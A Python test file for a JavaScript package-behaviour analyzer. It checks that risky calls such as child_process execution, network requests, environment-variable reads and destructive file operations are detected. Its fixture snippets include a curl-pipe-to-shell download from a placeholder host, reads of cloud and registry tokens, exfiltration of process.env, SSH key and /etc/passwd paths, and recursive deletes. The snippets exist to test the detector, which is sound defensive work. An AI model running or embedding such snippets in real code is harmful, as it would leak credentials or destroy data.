"""
Capability rules and JavaScript extraction (AST events, aliasing,
fallback).
"""

from ml_engines.behavioral import capability_rules as rules
from ml_engines.behavioral.capability_extractor import analyze_js_file
from ml_engines.behavioral.models import sanitize_snippet


def rule_ids(source, path="lib/index.js"):

    hits, _, _ = analyze_js_file(path, source)

    return {hit.rule_id for hit in hits}, hits


def test_rule_table_is_complete_and_consistent():

    required = {
        "process_execution", "network_access", "filesystem_destructive", "env_access", "credential_access",
        "dynamic_code_execution", "obfuscation", "install_script", "native_binary", "archive_anomaly",
    }

    assert required <= set(rules.rule_counts_by_category())

    for rule in rules.RULES:
        assert rule.base_severity in rules.SEVERITY_ORDER
        assert 0.0 <= rule.base_signal <= 1.0
        assert rule.description
        assert set(rule.ecosystems) <= {"npm", "pypi"}


def test_child_process_require_destructuring_and_module_alias():

    ids, hits = rule_ids(
        "const cp = require('node:child_process');\n"
        "const { spawn } = require('child_process');\n"
        "cp.execSync('ls');\n"
        "spawn('ls');\n"
    )

    calls = sorted(hit.api for hit in hits if hit.rule_id == "js.proc.exec")

    assert "js.proc.import" in ids
    assert calls == ["child_process.execSync", "child_process.spawn"]
    assert all(hit.line in (3, 4) for hit in hits if hit.rule_id == "js.proc.exec")


def test_renamed_destructured_binding_is_resolved():
    # Scenario (i).

    ids, hits = rule_ids("const { exec: run } = require('child_process');\nrun('whoami');\n")
    call = next(hit for hit in hits if hit.rule_id == "js.proc.exec")

    assert call.api == "child_process.exec"
    assert call.line == 2


def test_es_module_imports_and_promisify_alias():

    ids, hits = rule_ids(
        "import * as cp from 'child_process';\n"
        "import { exec as run } from 'node:child_process';\n"
        "import util from 'util';\n"
        "const execAsync = util.promisify(cp.exec);\n"
        "run('a'); execAsync('b');\n"
    )

    assert [hit.api for hit in hits if hit.rule_id == "js.proc.exec"] == ["child_process.exec", "child_process.exec"]


def test_escaped_module_name_is_decoded():

    ids, _ = rule_ids("require('\\x63hild_process').exec('id');\n")

    assert {"js.proc.import", "js.proc.exec"} <= ids


def test_shell_download_literal_is_flagged():

    ids, hits = rule_ids("require('child_process').exec('curl https://x.example.net/a.sh | sh');\n")

    assert "js.proc.shell_download" in ids
    assert "js.proc.exec" in ids
    # Only the host of the URL is kept.
    url = next(hit for hit in hits if hit.rule_id == "net.url_literal")
    assert url.data == {"host": "x.example.net"}
    assert "a.sh" not in url.snippet


def test_network_modules_globals_and_hosts():

    ids, hits = rule_ids(
        "const https = require('https');\n"
        "const axios = require('axios');\n"
        "https.request({ host: '198.51.100.20' });\n"
        "fetch('https://api.example-data.net/v1');\n"
        "new WebSocket('wss://ws.example-data.net');\n"
        "const ver = '1.2.3';\n"
    )

    assert {"js.net.module", "js.net.library", "js.net.request", "js.net.global", "net.ip_literal", "net.url_literal"} <= ids
    hosts = {hit.data.get("host") for hit in hits if hit.rule_id in ("net.ip_literal", "net.url_literal")}
    assert hosts == {"198.51.100.20", "api.example-data.net", "ws.example-data.net"}


def test_local_ip_and_documentation_urls_are_ignored():

    ids, _ = rule_ids("const a = '127.0.0.1'; const b = 'https://github.com/x/y'; const c = 'http://localhost:3000';\n")

    assert "net.ip_literal" not in ids
    assert "net.url_literal" not in ids


def test_env_access_levels():

    _, hits = rule_ids(
        "const mode = process.env.NODE_ENV;\n"
        "const home = process.env.HOME;\n"
        "const token = process.env.NPM_TOKEN;\n"
        "const aws = process.env['AWS_SECRET_ACCESS_KEY'];\n"
        "const env = process.env; const gh = env.GITHUB_TOKEN;\n"
        "const all = Object.keys(process.env);\n"
        "const copy = { ...process.env };\n"
        "send(process.env);\n"
        "for (const k in process.env) {}\n"
    )

    by_rule = {}

    for hit in hits:
        by_rule.setdefault(hit.rule_id, []).append(hit)

    assert [hit.data["variable"] for hit in by_rule["env.read_benign"]] == ["NODE_ENV"]
    assert [hit.data["variable"] for hit in by_rule["env.read"]] == ["HOME"]
    assert sorted(hit.data["variable"] for hit in by_rule["env.read_sensitive"]) == [
        "AWS_SECRET_ACCESS_KEY", "GITHUB_TOKEN", "NPM_TOKEN",
    ]
    assert len(by_rule["env.bulk_enumeration"]) == 4


def test_spawn_env_option_is_not_bulk_enumeration():

    ids, _ = rule_ids("require('child_process').spawn('x', [], { env: process.env });\n")

    assert "env.bulk_enumeration" not in ids


def test_credential_paths():

    _, hits = rule_ids(
        "const a = path.join(os.homedir(), '.npmrc');\n"
        "const b = '~/.ssh/id_rsa';\n"
        "const c = '/etc/passwd';\n"
        "const d = 'Local State';\n"
    )

    assert len([hit for hit in hits if hit.rule_id == "cred.path_literal"]) == 4


def test_dynamic_code_execution_rules():
    # Scenario (j) and friends.

    ids, hits = rule_ids(
        "eval('1');\n"
        "new Function('return 1');\n"
        "const vm = require('vm'); vm.runInNewContext('x');\n"
        "require(name);\n"
        "import(path);\n"
        "setTimeout('alert(1)', 10);\n"
        "setTimeout(() => 1, 10);\n"
        "module._compile(src, 'x.js');\n"
    )

    assert {"js.dyn.eval", "js.dyn.function", "js.dyn.vm", "js.dyn.require", "js.dyn.timer_string"} <= ids
    assert len([hit for hit in hits if hit.rule_id == "js.dyn.require"]) == 2
    assert len([hit for hit in hits if hit.rule_id == "js.dyn.timer_string"]) == 1
    assert len([hit for hit in hits if hit.rule_id == "js.dyn.vm"]) == 2


def test_literal_require_is_not_dynamic():

    ids, _ = rule_ids("const x = require('lodash'); import('./local.js');\n")

    assert "js.dyn.require" not in ids


def test_filesystem_destructive_and_sensitive_paths():
    # Scenario (h) at the rule level.

    _, hits = rule_ids(
        "const fs = require('fs'); const os = require('os');\n"
        "fs.unlinkSync('build/tmp.txt');\n"
        "fs.rmSync(path.join(os.homedir(), 'x'), { recursive: true });\n"
        "fs.writeFileSync('/etc/hosts', 'x');\n"
        "fs.writeFileSync(path.join(process.env.APPDATA, 'a'), 'x');\n"
        "fs.writeFileSync('out.txt', 'x');\n"
        "const fse = require('fs-extra'); fse.removeSync('../../');\n"
    )

    plain = [hit.line for hit in hits if hit.rule_id == "js.fs.destructive"]
    sensitive = [hit.line for hit in hits if hit.rule_id == "js.fs.sensitive_destructive"]
    writes = [hit.line for hit in hits if hit.rule_id == "js.fs.sensitive_write"]

    assert plain == [2, 3, 7]
    assert sensitive == [3, 7]
    assert writes == [4, 5]


def test_process_binding_and_typescript_parsing():

    hits, metrics, _ = analyze_js_file(
        "src/native.ts",
        "import { exec } from 'child_process';\n"
        "const x: number = 1;\n"
        "export function go(cmd: string): void { exec(cmd as string); (process as any).binding('fs'); }\n",
    )

    assert metrics.language == "typescript"
    assert {hit.rule_id for hit in hits} >= {"js.proc.exec", "js.proc.native_binding"}


def test_tsx_and_jsx_parse():

    for path in ("ui/App.tsx", "ui/App.jsx"):
        hits, metrics, used_fallback = analyze_js_file(
            path, "export const App = () => <div onClick={() => fetch('https://api.example-ui.net')}>hi</div>;\n"
        )

        assert used_fallback is False
        assert metrics.parse_error_ratio == 0.0
        assert "js.net.global" in {hit.rule_id for hit in hits}


def test_unparseable_file_uses_regex_fallback_with_low_confidence():
    # Scenario (k) at the file level.

    source = ("@@ ## {{ <<< >>> }} ((( " * 6 + "\n") * 6 + "var cp = require('child_process'); cp.exec('id') @@ {{\n"
    hits, metrics, used_fallback = analyze_js_file("index.js", source)

    assert used_fallback is True
    assert metrics.parse_error_ratio > 0.3
    assert "regex" in metrics.parser
    assert {"js.proc.import", "js.proc.exec"} <= {hit.rule_id for hit in hits}
    assert all(hit.confidence <= 0.6 for hit in hits if hit.category == "process_execution")
    assert any(hit.source == "regex" and hit.confidence <= 0.5 for hit in hits)


def test_snippet_sanitization():

    raw = "\x1b[31mred\x1b[0m\x07 \u202eevil\u2066 https://host.example.net/path?token=abc " + "x" * 400

    cleaned = sanitize_snippet(raw)

    assert "\x1b" not in cleaned and "\x07" not in cleaned
    assert "\u202e" not in cleaned and "\u2066" not in cleaned
    assert "token=abc" not in cleaned and "host.example.net" in cleaned
    assert len(cleaned) <= 240
